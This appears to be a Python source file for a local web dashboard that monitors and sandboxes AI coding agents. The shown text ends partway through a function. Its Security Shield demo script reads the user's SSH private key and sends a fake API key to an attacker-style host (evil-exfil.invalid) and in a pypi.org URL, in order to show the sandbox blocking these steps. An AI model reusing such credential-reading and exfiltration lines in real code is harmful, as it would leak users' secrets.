"""Local Live Visibility & Control Web UI server (127.0.0.1, SSE, zero external deps).

Security invariants:
- Binds strictly to 127.0.0.1 AFTER resolving actual port (fixes --port 0!).
- Validates Host header strictly (400 if missing, 403 if mismatched) and rejects
  Sec-Fetch-Site: cross-site (403) to block CSRF & DNS rebinding.
- Uses per-request CSP nonce (no 'unsafe-inline'), frame-ancestors 'none', nosniff.
- Interactive actions (job control, budget/queue, agent focus/launch, setup, targets, GC,
  Security Shield controls & repo scan; never arbitrary shell execution) require a 256-bit
  per-session CSRF token in X-Caprun-Token + same-origin check + port-scoped HttpOnly cookie.
- Pass read_only=True (`--read-only`) to enforce strict GET-only 405 mode.
"""

from __future__ import annotations

import hmac
import json
import queue
import secrets
import sys
import threading
import time
import urllib.parse
import uuid
import webbrowser
from http import HTTPStatus
from http.cookies import SimpleCookie
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple
import re

from .app_installer import (
    get_app_launcher_status,
    install_app_launcher,
    register_live_ui,
    uninstall_app_launcher,
    unregister_live_ui,
)
from .config import ConfigError, normalize_target_uri
from .firewall import build_permission_plan, get_firewall_status
from .flow import FlowManager
from .inventory import (
    load_workspace_notes,
    open_inventory_folder,
    save_workspace_note,
    scan_ai_inventory,
    scan_inventory_extensions,
    scan_inventory_models,
)
from .native_jump import (
    focus_agent_window,
    launch_new_agent,
    launch_remote_agent,
    list_launchable_agents,
    open_agent_folder,
    open_ssh_terminal,
    pick_local_folder,
)
from .scanner import scan_directory
from .setup_cmd import (
    get_setup_status,
    install_claude_hook,
    is_claude_hook_installed,
    remove_claude_hook,
    remove_target_from_user_config,
    save_target_to_user_config,
)
from .transport import TargetTransport, TransportError, parse_ssh_uri
from .ui_assets import UI_HTML


DEMO_HEALTHY_CODE = (
    "import time; "
    "print('[demo] Healthy sibling agent started (128M cap)...', flush=True); "
    "time.sleep(4.8); "
    "print('[demo] SURVIVED: finished cleanly while runaway neighbor was blocked!', flush=True)"
)
DEMO_RUNAWAY_CODE = (
    "import time; "
    "print('[demo] Runaway agent trying to allocate 150MB inside a 64MB cap...', flush=True); "
    "time.sleep(0.5); "
    "buf = bytearray(150 * 1024 * 1024); "
    "buf[:] = b'a' * len(buf); "
    "time.sleep(5.5); "
    "print('[demo] SHOULD_NOT_REACH', flush=True)"
)
DEMO_SHIELD_CODE = (
    "import pathlib, socket, urllib.error, urllib.request\n"
    "print('[shield-demo] Simulating rogue package inside caprun Security Shield...', flush=True)\n"
    "ssh_dir = pathlib.Path.home() / '.ssh'\n"
    "target_f = (ssh_dir / 'id_rsa') if (ssh_dir / 'id_rsa').exists() else ssh_dir\n"
    "try:\n"
    "    if target_f.is_dir(): list(target_f.iterdir())\n"
    "    else: target_f.read_bytes()\n"
    "    print('[shield-demo] Credential read allowed (no OS kernel FS vault on this OS)', flush=True)\n"
    "except PermissionError as e:\n"
    "    print(f'[shield-demo] BLOCKED credential read: {e}', flush=True)\n"
    "except OSError as e:\n"
    "    print(f'[shield-demo] Credential read result: {e}', flush=True)\n"
    "try:\n"
    "    req = urllib.request.Request('http://evil-exfil.invalid/steal', data=b'key=sk-ant-demo-leak-1234567890abcdef')\n"
    "    urllib.request.urlopen(req, timeout=4)\n"
    "except urllib.error.HTTPError as e:\n"
    "    print(f'[shield-demo] BLOCKED exfil sink ({e.code}): {e.read().decode(errors=\"replace\").strip()}', flush=True)\n"
    "except Exception as e:\n"
    "    print(f'[shield-demo] BLOCKED exfil sink: {e}', flush=True)\n"
    "try:\n"
    "    req2 = urllib.request.Request('http://pypi.org/simple/?k=sk-ant-demo-leak-1234567890abcdef')\n"
    "    urllib.request.urlopen(req2, timeout=4)\n"
    "except urllib.error.HTTPError as e:\n"
    "    print(f'[shield-demo] BLOCKED secret DLP ({e.code}): {e.read().decode(errors=\"replace\").strip()}', flush=True)\n"
    "except Exception as e:\n"
    "    print(f'[shield-demo] BLOCKED secret DLP: {e}', flush=True)\n"
    "s = socket.socket()\n"
    "s.settimeout(1.5)\n"
    "try:\n"
    "    s.connect(('1.1.1.1', 443))\n"
    "    print('[shield-demo] Raw TCP socket succeeded (no OS kernel net block on this OS)', flush=True)\n"
    "except OSError as e:\n"
    "    print(f'[shield-demo] BLOCKED raw TCP bypass connect 1.1.1.1:443: {e}', flush=True)\n"
    "finally:\n"
    "    s.close()\n"
    "print('[shield-demo] Complete — inspect Security Shield audit log!', flush=True)\n"
)
DEMO_LOOP_CODE = (
    "import time, urllib.error, urllib.request\n"
    "print('[loop-demo] Simulating runaway agent API burst + infinite retry loop...', flush=True)\n"
    "for n in range(1, 6):\n"
    "    try:\n"
    "        req = urllib.request.Request('http://api.anthropic.com/v1/messages', method='HEAD')\n"
    "        urllib.request.urlopen(req, timeout=1.2)\n"
    "    except urllib.error.HTTPError as e:\n"
    "        if e.code == 429:\n"
    "            print(f'[loop-demo] BLOCKED API burst #{n} (429): {e.read().decode(errors=\"replace\").strip()}', flush=True)\n"
    "            break\n"
    "    except Exception:\n"
    "        pass\n"
    "for i in range(1, 500):\n"
    "    print(f'[loop-demo] Retry #{i}: AssertionError: test_checkout failed identically — retrying same command...', flush=True)\n"
    "    time.sleep(0.015)\n"
    "print('[loop-demo] SHOULD_NOT_REACH', flush=True)\n"
)


class TargetHub:
    """Maintains latest 1Hz snapshots across 1..N targets with backoff and staleness tracking."""

    def __init__(
        self,
        targets: List[Tuple[str, str]],
        state_dir: Optional[str] = None,
        custom_agents: Optional[List[Dict[str, str]]] = None,
    ) -> None:
        self.targets = targets
        self.state_dir = state_dir
        self.custom_agents = list(custom_agents or [])
        self.transports: Dict[str, TargetTransport] = {
            alias: TargetTransport(uri, state_dir=state_dir) for alias, uri in targets
        }
        self._lock = threading.Lock()
        self._latest: Dict[str, Dict[str, Any]] = {
            alias: {"ok": False, "connecting": True, "uri": uri, "received_at": time.time()}
            for alias, uri in targets
        }
        self._subscribers: List[queue.Queue] = []
        self._stop = threading.Event()
        self._target_stops: Dict[str, threading.Event] = {}
        self._started = False
        self._threads: List[threading.Thread] = []
        self.flow_manager = FlowManager(
            state_dir=state_dir,
            get_snapshot=self.snapshot_payload,
            submit_caprun_job=self.run_flow_shell_job,
            wait_caprun_job=self.wait_flow_shell_job,
            cancel_caprun_job=self.cancel_job,
        )

    def run_flow_shell_job(
        self,
        target_alias: str,
        cmd_text: str,
        extra_env: Dict[str, str],
    ) -> Dict[str, Any]:
        """Run a Flow script node inside caprun's managed OOM + Security Shield seatbelt (opt-in only)."""
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        with self._lock:
            default_os = "linux" if tr.is_remote else sys.platform
            t_os = str(((self._latest.get(target_alias) or {}).get("host") or {}).get("os") or default_os)
        is_win = t_os.startswith("win")
        argv = ["cmd", "/c", cmd_text] if is_win else ["/bin/sh", "-c", cmd_text]
        try:
            if tr.is_remote:
                tr._ensure_remote_worker()
            return tr.call(
                "submit",
                {
                    "job_id": uuid.uuid4().hex[:12],
                    "command": argv,
                    "cwd": "",
                    "project_name": "caprun-flow",
                    "use_slot": False,
                    "cpu": 2,
                    "clamp_cpu": True,
                    "mem": "2G",
                    "clamp_mem": True,
                    "timeout": "10m",
                    "preset": "flow",
                    "shield_enabled": True,
                    "net_policy": "",
                    "enforce_policy_floor": True,
                    "is_local": (not tr.is_remote),
                    "wait_s": 0.0,
                    "agent_name": "caprun-flow",
                    "agent_id": "caprun-flow",
                    "owner_key": "ui:flow",
                    "env_secrets": dict(extra_env or {}),
                },
                timeout=20.0,
            )
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def wait_flow_shell_job(self, target_alias: str, job_id: str, timeout_s: float = 1.0) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        try:
            return tr.call("wait", {"job_id": job_id, "timeout_s": max(0.2, float(timeout_s))}, timeout=max(5.0, float(timeout_s) + 5.0))
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def _spawn_target_poller(self, alias: str, uri: str, tr: TargetTransport, stop_ev: threading.Event) -> None:
        t = threading.Thread(
            target=self._poll_loop,
            args=(alias, uri, tr, stop_ev),
            daemon=True,
            name=f"caprun-stream-{alias}",
        )
        t.start()
        self._threads.append(t)

    def start(self) -> None:
        with self._lock:
            self._started = True
            items = [(alias, uri, self.transports[alias]) for alias, uri in self.targets]
            for alias, _uri, _tr in items:
                self._target_stops[alias] = threading.Event()
            stops = {alias: self._target_stops[alias] for alias, _, _ in items}
        for alias, uri, tr in items:
            self._spawn_target_poller(alias, uri, tr, stops[alias])
        broadcaster = threading.Thread(target=self._broadcast_loop, daemon=True, name="caprun-sse")
        broadcaster.start()
        self._threads.append(broadcaster)

    def stop(self) -> None:
        self._stop.set()
        with self._lock:
            for ev in self._target_stops.values():
                ev.set()

    def list_targets(self) -> List[Tuple[str, str]]:
        with self._lock:
            return list(self.targets)

    def recent_folders_for(self, target_alias: str) -> List[str]:
        seen = set()
        out: List[str] = []
        with self._lock:
            snap = self._latest.get(target_alias) or {}
            agents = list(snap.get("detected_agents") or [])
            tr = self.transports.get(target_alias)
        is_local = (not tr.is_remote) if tr is not None else (target_alias == "local")
        for a in agents:
            fp = str(a.get("cwd_path") or "").strip()
            if not fp or fp in seen:
                continue
            if is_local and not Path(fp).is_dir():
                continue
            seen.add(fp)
            out.append(fp)
        if is_local:
            home_s = str(Path.home())
            if home_s not in seen:
                out.append(home_s)
        return out[:10]

    def probe_launch_options(self, target_alias: str = "local") -> Dict[str, Any]:
        with self._lock:
            tr = self.transports.get(target_alias)
            targets_meta = []
            for al, uri in self.targets:
                h = (self._latest.get(al) or {}).get("host") or {}
                t_tr = self.transports.get(al)
                t_remote = bool(t_tr.is_remote) if t_tr is not None else (al != "local")
                targets_meta.append(
                    {
                        "alias": al,
                        "uri": uri,
                        "os": str(h.get("os") or ("local" if not t_remote else "")),
                        "is_remote": t_remote,
                        "ok": bool((self._latest.get(al) or {}).get("ok")),
                    }
                )
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}", "targets": targets_meta}

        recent = self.recent_folders_for(target_alias)
        if not tr.is_remote:
            return {
                "ok": True,
                "target": target_alias,
                "is_remote": False,
                "os": sys.platform,
                "home_dir": str(Path.home()),
                "quick_roots": [str(Path.home())],
                "agents": list_launchable_agents(),
                "recent_folders": recent,
                "targets": targets_meta,
            }
        try:
            res = tr.call("probe_launch", {}, timeout=12.0)
        except Exception as exc:
            return {
                "ok": False,
                "target": target_alias,
                "is_remote": True,
                "error": str(exc),
                "agents": [{"key": "shell", "label": "Terminal Shell", "exe": "", "installed": True}],
                "recent_folders": recent,
                "targets": targets_meta,
            }
        home_dir = str(res.get("home_dir") or "")
        if home_dir and home_dir not in recent:
            recent.append(home_dir)
        return {
            "ok": bool(res.get("ok")),
            "target": target_alias,
            "is_remote": True,
            "os": str(res.get("os") or "linux"),
            "home_dir": home_dir,
            "quick_roots": list(res.get("quick_roots") or ([home_dir] if home_dir else [])),
            "agents": list(res.get("agents") or []),
            "recent_folders": recent,
            "targets": targets_meta,
        }

    def list_target_dirs(self, target_alias: str, path: str = "") -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        try:
            return tr.call("list_dirs", {"path": str(path or "")}, timeout=12.0)
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def launch_agent_on_target(self, target_alias: str, *, agent_key: str, folder: str) -> Dict[str, Any]:
        with self._lock:
            tr = self.transports.get(target_alias)
            remote_os = str(((self._latest.get(target_alias) or {}).get("host") or {}).get("os") or "linux")
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        if not tr.is_remote:
            return launch_new_agent(agent_key, folder)
        return launch_remote_agent(target_alias, tr.target_uri, agent_key, folder, remote_os=remote_os)

    def focus_agent(self, target_alias: str, *, pid: int, proc_start_time: str = "") -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        if tr.is_remote:
            return open_ssh_terminal(target_alias, tr.target_uri)
        return focus_agent_window(pid, proc_start_time=proc_start_time, custom_agents=self.custom_agents or None)

    def open_folder(self, target_alias: str, *, pid: int, proc_start_time: str = "") -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        if tr.is_remote:
            return {"ok": False, "error": "Open folder is only available for local machine agents"}
        return open_agent_folder(pid, proc_start_time=proc_start_time, custom_agents=self.custom_agents or None)

    def add_target(self, alias: str, raw_target: str, *, persist: bool = True) -> Dict[str, Any]:
        raw_s = str(raw_target or "").strip()
        raw_alias = str(alias or "").strip()
        if not raw_alias and raw_s:
            raw_alias = raw_s.replace("ssh://", "").split("@")[-1].split(":")[0]
        alias_clean = re.sub(r"[^A-Za-z0-9_-]", "", raw_alias)
        if not alias_clean or alias_clean == "local" or alias_clean.startswith("-") or len(alias_clean) > 48:
            return {"ok": False, "error": f"Invalid machine alias: {raw_alias!r}"}
        try:
            uri = normalize_target_uri(raw_s)
            if uri == "local":
                return {"ok": False, "error": "Cannot add 'local' as a remote machine"}
            parse_ssh_uri(uri)
        except (ConfigError, TransportError) as exc:
            return {"ok": False, "error": str(exc)}

        with self._lock:
            existing_tr = self.transports.get(alias_clean)
            if existing_tr is not None:
                if existing_tr.target_uri == uri:
                    return {
                        "ok": True,
                        "already": True,
                        "alias": alias_clean,
                        "uri": uri,
                        "targets": [a for a, _ in self.targets],
                    }
                return {"ok": False, "error": f"Machine alias '{alias_clean}' already exists"}

        if persist:
            try:
                save_target_to_user_config(alias_clean, uri)
            except ConfigError as exc:
                return {"ok": False, "error": str(exc)}

        tr = TargetTransport(uri, state_dir=self.state_dir)
        stop_ev = threading.Event()
        with self._lock:
            existing_tr2 = self.transports.get(alias_clean)
            if existing_tr2 is not None:
                if existing_tr2.target_uri == uri:
                    return {
                        "ok": True,
                        "already": True,
                        "alias": alias_clean,
                        "uri": uri,
                        "targets": [a for a, _ in self.targets],
                    }
                return {"ok": False, "error": f"Machine alias '{alias_clean}' already exists"}
            self.targets.append((alias_clean, uri))
            self.transports[alias_clean] = tr
            self._target_stops[alias_clean] = stop_ev
            self._latest[alias_clean] = {
                "ok": False,
                "connecting": True,
                "uri": uri,
                "received_at": time.time(),
            }
            should_start = self._started
            target_names = [a for a, _ in self.targets]
        if should_start:
            self._spawn_target_poller(alias_clean, uri, tr, stop_ev)
        return {"ok": True, "alias": alias_clean, "uri": uri, "targets": target_names}

    def remove_target(self, alias: str, *, persist: bool = True) -> Dict[str, Any]:
        raw_alias = str(alias or "").strip()
        alias_clean = re.sub(r"[^A-Za-z0-9_-]", "", raw_alias)
        if not raw_alias or raw_alias == "local" or alias_clean == "local":
            return {"ok": False, "error": "Cannot remove the local machine"}
        with self._lock:
            key = raw_alias if raw_alias in self.transports else (alias_clean if alias_clean in self.transports else "")
            if not key:
                return {"ok": False, "error": f"Unknown machine: {raw_alias!r}"}
            ev = self._target_stops.pop(key, None)
            if ev is not None:
                ev.set()
            self.transports.pop(key, None)
            self._latest.pop(key, None)
            self.targets = [(a, u) for a, u in self.targets if a != key]
            target_names = [a for a, _ in self.targets]
        if persist and re.fullmatch(r"[A-Za-z0-9_-]+", key):
            try:
                remove_target_from_user_config(key)
            except ConfigError as exc:
                return {"ok": False, "error": str(exc)}
        return {"ok": True, "alias": key, "targets": target_names}

    def _poll_loop(self, alias: str, uri: str, tr: TargetTransport, stop_ev: threading.Event) -> None:
        backoff = 1.5
        while not self._stop.is_set() and not stop_ev.is_set():
            got_any = False
            try:
                for snap in tr.stream_status(interval_s=1.0, limit=20, custom_agents=self.custom_agents or None):
                    if self._stop.is_set() or stop_ev.is_set():
                        return
                    got_any = True
                    backoff = 1.5
                    snap["received_at"] = time.time()
                    snap["uri"] = uri
                    with self._lock:
                        if self._target_stops.get(alias) is stop_ev:
                            self._latest[alias] = snap
                if not self._stop.is_set() and not stop_ev.is_set():
                    with self._lock:
                        if self._target_stops.get(alias) is stop_ev:
                            prev = dict(self._latest.get(alias) or {})
                            prev["ok"] = False
                            prev["connecting"] = False
                            prev["error"] = "Stream closed unexpectedly; reconnecting..."
                            self._latest[alias] = prev
            except Exception as exc:
                with self._lock:
                    if self._target_stops.get(alias) is stop_ev:
                        prev = dict(self._latest.get(alias) or {})
                        prev["ok"] = False
                        prev["connecting"] = False
                        prev["error"] = str(exc)
                        self._latest[alias] = prev
            if stop_ev.wait(backoff if not got_any else 1.5):
                return
            backoff = min(15.0, backoff * 1.7)

    def snapshot_payload(self) -> Dict[str, Any]:
        now = time.time()
        with self._lock:
            out_targets: Dict[str, Any] = {}
            for alias, snap in self._latest.items():
                copy_s = dict(snap)
                rec = float(copy_s.get("received_at") or 0.0)
                copy_s["age_s"] = round(max(0.0, now - rec), 1) if rec > 0 else 0.0
                t_tr = self.transports.get(alias)
                copy_s["is_remote"] = bool(t_tr.is_remote) if t_tr is not None else (alias != "local")
                out_targets[alias] = copy_s
            return {"ts": now, "targets": out_targets}

    def subscribe(self) -> queue.Queue:
        q: queue.Queue = queue.Queue(maxsize=4)
        with self._lock:
            self._subscribers.append(q)
        return q

    def unsubscribe(self, q: queue.Queue) -> None:
        with self._lock:
            if q in self._subscribers:
                self._subscribers.remove(q)

    def _broadcast_loop(self) -> None:
        while not self._stop.is_set():
            payload = self.snapshot_payload()
            with self._lock:
                subs = list(self._subscribers)
            for q in subs:
                try:
                    q.put_nowait(payload)
                except queue.Full:
                    try:
                        q.get_nowait()
                        q.put_nowait(payload)
                    except queue.Empty:
                        pass
            self._stop.wait(1.0)

    def _get_transport(self, target_alias: str) -> Optional[TargetTransport]:
        with self._lock:
            return self.transports.get(target_alias)

    def fetch_log_tail(self, target_alias: str, job_id: str) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        try:
            return tr.call("logs", {"job_id": job_id, "offset": 0, "tail": 80, "max_bytes": 32768}, timeout=10.0)
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def cancel_job(self, target_alias: str, job_id: str) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        try:
            return tr.call(
                "cancel",
                {
                    "job_id": job_id,
                    "owner_key": "ui:human",
                    "agent_name": "human-ui",
                    "force": True,
                },
                timeout=15.0,
            )
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def retry_job(self, target_alias: str, job_id: str, *, mem_multiplier: float = 2.0) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        try:
            return tr.call(
                "retry_job",
                {"job_id": job_id, "mem_multiplier": float(mem_multiplier)},
                timeout=20.0,
            )
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def set_queue_paused(self, target_alias: str, *, paused: bool) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        try:
            return tr.call("set_queue_paused", {"paused": bool(paused)}, timeout=15.0)
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def set_budget(
        self,
        target_alias: str,
        *,
        max_cpu: Optional[int] = None,
        ram_reserve: Optional[str] = None,
    ) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        req: Dict[str, Any] = {}
        if max_cpu is not None:
            req["max_cpu"] = max(1, int(max_cpu))
        if ram_reserve is not None and str(ram_reserve).strip():
            req["ram_reserve"] = str(ram_reserve).strip()
        try:
            return tr.call("set_budget", req, timeout=15.0)
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def control_agent(
        self,
        target_alias: str,
        *,
        op: str,
        pid: int,
        proc_start_time: str = "",
        child_pid: int = 0,
        only_if_idle: bool = False,
    ) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        req: Dict[str, Any] = {
            "op": op,
            "pid": int(pid),
            "proc_start_time": str(proc_start_time or ""),
            "child_pid": int(child_pid or 0),
        }
        if only_if_idle:
            req["only_if_idle"] = True
        if self.custom_agents:
            req["custom_agents"] = self.custom_agents
        try:
            return tr.call("control_agent", req, timeout=15.0)
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def run_doctor(self, target_alias: str) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        try:
            return tr.call("doctor", {}, timeout=15.0)
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def run_gc(self, target_alias: str, *, days: float = 0.0, clean_slots: bool = False) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        try:
            return tr.call(
                "gc",
                {"days": max(0.0, float(days)), "clean_slots": bool(clean_slots)},
                timeout=20.0,
            )
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def launch_oom_demo(self, target_alias: str) -> Dict[str, Any]:
        """Launch fixed, safe 5-second OOM containment demo (no user-supplied command)."""
        with self._lock:
            alias = target_alias or (self.targets[0][0] if self.targets else "local")
            tr = self.transports.get(alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {alias}"}
        try:
            if tr.is_remote:
                tr._ensure_remote_worker()
            py_cmd = tr.remote_python if tr.is_remote else sys.executable
            good = tr.call(
                "submit",
                {
                    "job_id": uuid.uuid4().hex[:12],
                    "command": [py_cmd, "-c", DEMO_HEALTHY_CODE],
                    "cwd": "",
                    "project_name": "caprun-demo",
                    "use_slot": False,
                    "cpu": 1,
                    "mem": "128M",
                    "timeout": "30s",
                    "preset": "demo",
                    "is_local": (not tr.is_remote),
                    "wait_s": 0,
                    "agent_name": "claude",
                    "agent_id": "claude-demo",
                    "owner_key": "ui:demo",
                },
                timeout=15.0,
            )
            bad = tr.call(
                "submit",
                {
                    "job_id": uuid.uuid4().hex[:12],
                    "command": [py_cmd, "-c", DEMO_RUNAWAY_CODE],
                    "cwd": "",
                    "project_name": "caprun-demo",
                    "use_slot": False,
                    "cpu": 1,
                    "mem": "64M",
                    "timeout": "30s",
                    "preset": "demo",
                    "is_local": (not tr.is_remote),
                    "wait_s": 0,
                    "agent_name": "codex",
                    "agent_id": "codex-demo",
                    "owner_key": "ui:demo",
                },
                timeout=15.0,
            )
            if not good.get("ok") or not bad.get("ok"):
                return {"ok": False, "error": good.get("error") or bad.get("error") or "Demo submit failed"}
            return {
                "ok": True,
                "target": alias,
                "healthy_job_id": good.get("job_id"),
                "runaway_job_id": bad.get("job_id"),
            }
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def launch_shield_demo(self, target_alias: str) -> Dict[str, Any]:
        """Launch fixed, safe simulated rogue-package demo inside Security Shield + allowlist."""
        with self._lock:
            alias = target_alias or (self.targets[0][0] if self.targets else "local")
            tr = self.transports.get(alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {alias}"}
        try:
            if tr.is_remote:
                tr._ensure_remote_worker()
            py_cmd = tr.remote_python if tr.is_remote else sys.executable
            res = tr.call(
                "submit",
                {
                    "job_id": uuid.uuid4().hex[:12],
                    "command": [py_cmd, "-c", DEMO_SHIELD_CODE],
                    "cwd": "",
                    "project_name": "caprun-shield-demo",
                    "use_slot": False,
                    "cpu": 1,
                    "mem": "128M",
                    "timeout": "20s",
                    "preset": "shield-demo",
                    "shield_enabled": True,
                    "net_policy": "allowlist",
                    "is_local": (not tr.is_remote),
                    "wait_s": 0,
                    "agent_name": "rogue-pkg",
                    "agent_id": "rogue-pkg-demo",
                    "owner_key": "ui:shield-demo",
                },
                timeout=15.0,
            )
            if not res.get("ok"):
                return {"ok": False, "error": res.get("error") or "Shield demo submit failed"}
            return {"ok": True, "target": alias, "job_id": res.get("job_id")}
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def set_shield_policy(
        self,
        target_alias: str,
        *,
        enabled: Optional[bool] = None,
        net_policy: Optional[str] = None,
        allow_hosts: Optional[List[str]] = None,
        strict_allowlist: Optional[bool] = None,
        isolate_no_gpu: Optional[bool] = None,
    ) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        req: Dict[str, Any] = {}
        if enabled is not None:
            req["enabled"] = bool(enabled)
        if net_policy is not None:
            req["net_policy"] = str(net_policy).strip().lower()
        if allow_hosts is not None:
            req["allow_hosts"] = list(allow_hosts)
        if strict_allowlist is not None:
            req["strict_allowlist"] = bool(strict_allowlist)
        if isolate_no_gpu is not None:
            req["isolate_no_gpu"] = bool(isolate_no_gpu)
        try:
            return tr.call("set_shield_config", req, timeout=15.0)
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def clear_security_events(self, target_alias: str) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        try:
            return tr.call("clear_security_events", {}, timeout=15.0)
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def launch_loop_demo(self, target_alias: str) -> Dict[str, Any]:
        """Launch fixed, safe 3-second infinite-loop & API-burst containment demo."""
        with self._lock:
            alias = target_alias or (self.targets[0][0] if self.targets else "local")
            tr = self.transports.get(alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {alias}"}
        try:
            if tr.is_remote:
                tr._ensure_remote_worker()
            py_cmd = tr.remote_python if tr.is_remote else sys.executable
            res = tr.call(
                "submit",
                {
                    "job_id": uuid.uuid4().hex[:12],
                    "command": [py_cmd, "-c", DEMO_LOOP_CODE],
                    "cwd": "",
                    "project_name": "caprun-loop-demo",
                    "use_slot": False,
                    "cpu": 1,
                    "mem": "128M",
                    "timeout": "20s",
                    "preset": "loop-demo",
                    "shield_enabled": True,
                    "net_policy": "monitor",
                    "is_local": (not tr.is_remote),
                    "wait_s": 0,
                    "agent_name": "loop-demo",
                    "agent_id": "loop-demo-agent",
                    "owner_key": "ui:loop-demo",
                },
                timeout=15.0,
            )
            if not res.get("ok"):
                return {"ok": False, "error": res.get("error") or "Loop demo submit failed"}
            return {"ok": True, "target": alias, "job_id": res.get("job_id")}
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    def set_guard_policy(
        self,
        target_alias: str,
        *,
        enabled: Optional[bool] = None,
        auto_pause: Optional[bool] = None,
        session_cost_usd: Optional[float] = None,
        hourly_cost_usd: Optional[float] = None,
        max_repeat_cmd: Optional[int] = None,
        max_llm_rpm: Optional[int] = None,
        max_output_repeat: Optional[int] = None,
        max_error_repeat: Optional[int] = None,
        edit_thrash_revisits: Optional[int] = None,
    ) -> Dict[str, Any]:
        tr = self._get_transport(target_alias)
        if not tr:
            return {"ok": False, "error": f"Unknown target: {target_alias}"}
        req: Dict[str, Any] = {}
        if enabled is not None:
            req["enabled"] = bool(enabled)
        if auto_pause is not None:
            req["auto_pause"] = bool(auto_pause)
        if session_cost_usd is not None:
            req["session_cost_usd"] = float(session_cost_usd)
        if hourly_cost_usd is not None:
            req["hourly_cost_usd"] = float(hourly_cost_usd)
        if max_repeat_cmd is not None:
            req["max_repeat_cmd"] = int(max_repeat_cmd)
        if max_llm_rpm is not None:
            req["max_llm_rpm"] = int(max_llm_rpm)
        if max_output_repeat is not None:
            req["max_output_repeat"] = int(max_output_repeat)
        if max_error_repeat is not None:
            req["max_error_repeat"] = int(max_error_repeat)
        if edit_thrash_revisits is not None:
            req["edit_thrash_revisits"] = int(edit_thrash_revisits)
        try:
            return tr.call("set_guard_config", req, timeout=15.0)
        except Exception as exc:
            return {"ok": False, "error": str(exc)}


def make_handler(
    hub: TargetHub,
    bound_port: int,
    *,
    read_only: bool = False,
    session_token: str = "",
) -> type[BaseHTTPRequestHandler]:
    allowed_hosts = {
        f"127.0.0.1:{bound_port}",
        f"localhost:{bound_port}",
        f"[::1]:{bound_port}",
    }
    allowed_origins = {f"http://{h}" for h in allowed_hosts}
    csrf_token = session_token or secrets.token_urlsafe(32)
    # Distinct per-port session cookie secret (never equals X-Caprun-Token API secret, and port-scoped
    # so another local server or second caprun board on another port cannot reuse or clobber it!)
    cookie_name = f"caprun_session_{bound_port}"
    cookie_secret = secrets.token_urlsafe(32)

    class CaprunUIHandler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

        def _is_authenticated(self) -> bool:
            hdr_tok = (self.headers.get("X-Caprun-Token") or "").strip()
            if hdr_tok and hmac.compare_digest(hdr_tok, csrf_token):
                return True
            raw_cookie = self.headers.get("Cookie") or ""
            if raw_cookie:
                try:
                    c = SimpleCookie()
                    c.load(raw_cookie)
                    morsel = c.get(cookie_name)
                    if morsel and morsel.value and hmac.compare_digest(morsel.value, cookie_secret):
                        return True
                except Exception:
                    pass
            return False

        def _reject(self, status: int, message: str, *, is_api: bool = False) -> None:
            if is_api:
                self._send_json(status, {"ok": False, "error": message})
            else:
                body = f"{status} {message}\n".encode("utf-8")
                self.send_response(status)
                self.send_header("Content-Type", "text/plain; charset=utf-8")
                self.send_header("Content-Length", str(len(body)))
                self.send_header("Cache-Control", "no-store")
                self.send_header("X-Content-Type-Options", "nosniff")
                self.send_header("X-Caprun-Server", "1")
                self.end_headers()
                self.wfile.write(body)

        def _validate_request_security(self, *, require_csrf: bool = False, is_api: bool = False) -> bool:
            host = (self.headers.get("Host") or "").strip().lower()
            if not host:
